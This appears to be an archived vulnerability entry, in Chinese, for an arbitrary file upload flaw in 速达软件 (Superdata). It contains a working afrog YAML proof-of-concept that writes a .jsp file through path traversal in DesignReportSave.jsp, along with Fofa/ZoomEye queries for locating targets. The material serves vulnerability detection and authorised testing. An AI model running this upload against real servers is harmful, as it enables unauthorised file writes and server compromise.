---
title: 'superdata-designreportsave-fileupload: 速达软件任意文件上传漏洞'
cve: ''
severity: 高危
type: ''
vendor: ''
product: 速达软件
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/superdata-designreportsave-fileupload.yaml
biupoc_url: https://poc.biu.life/ti/Gn4hQiZ4XClMREyTNO50HSb9bghLmsMS1UhUYCR1XUyPgPKeZtkEKo1y7O2oFv0ee_MuX5nFFhFcPMT1720Wc9mzzGKA_Qr7tr7M4au17DRPole5VkyupgvnaQ3b-B_ZkkyHFA
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%80%9F%E8%BE%BE%E8%BD%AF%E4%BB%B6/%E9%80%9F%E8%BE%BE%E8%BD%AF%E4%BB%B6%E5%85%A8%E7%B3%BB%E4%BA%A7%E5%93%81%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2265302.html
- https://github.com/FeiNiao/superdata_fileupload
- https://www.rjtj.cn/news/show-6807.html
- https://blog.csdn.net/jjjj1029056414/article/details/134862083
- https://github.com/myh0st/scripts/blob/master/Superdata-OA-DesignReportSave-upload.py
---

# superdata-designreportsave-fileupload: 速达软件任意文件上传漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/Gn4hQiZ4XClMREyTNO50HSb9bghLmsMS1UhUYCR1XUyPgPKeZtkEKo1y7O2oFv0ee_MuX5nFFhFcPMT1720Wc9mzzGKA_Qr7tr7M4au17DRPole5VkyupgvnaQ3b-B_ZkkyHFA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：速达软件
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Fofa: app="速达软件-公司产品"ZoomEye: app:"速达软件 产品"

## PoC

```yaml
id: superdata-designreportsave-fileupload

info:
  name: 速达软件任意文件上传漏洞
  author: zan8in
  severity: high
  verified: true
  description: |-
    Fofa: app="速达软件-公司产品"
    ZoomEye: app:"速达软件 产品"
  reference: 
    - https://mp.weixin.qq.com/s/3JnIy0-lpacXFpPD6rB6gQ
  tags: superdata,fileread
  created: 2023/12/12

set:
  randstr: randomLowercase(4)
  randbody: randomLowercase(32)
rules:
  r0:
    request:
      method: POST
      path: /report/DesignReportSave.jsp?report=../{{randstr}}.jsp
      headers:
        Content-Type: application/octet-stream
      body: "{{randbody}}"
    expression: response.status == 200
  r1:
    request:
      method: GET
      path: /{{randstr}}.jsp
    expression: response.status == 200 && response.body.bcontains(bytes(randbody))
expression: r0() && r1()
```

独立文件：[`pocs/2025/2025_superdata-designreportsave-fileupload-速达软件任意文件上传漏洞.yaml`](../../pocs/2025/2025_superdata-designreportsave-fileupload-速达软件任意文件上传漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/superdata-designreportsave-fileupload.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E9%80%9F%E8%BE%BE%E8%BD%AF%E4%BB%B6/%E9%80%9F%E8%BE%BE%E8%BD%AF%E4%BB%B6%E5%85%A8%E7%B3%BB%E4%BA%A7%E5%93%81%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E4%B8%8A%E4%BC%A0%E6%BC%8F%E6%B4%9E.md
- https://cn-sec.com/archives/2265302.html
- https://github.com/FeiNiao/superdata_fileupload
- https://www.rjtj.cn/news/show-6807.html
- https://blog.csdn.net/jjjj1029056414/article/details/134862083
- https://github.com/myh0st/scripts/blob/master/Superdata-OA-DesignReportSave-upload.py
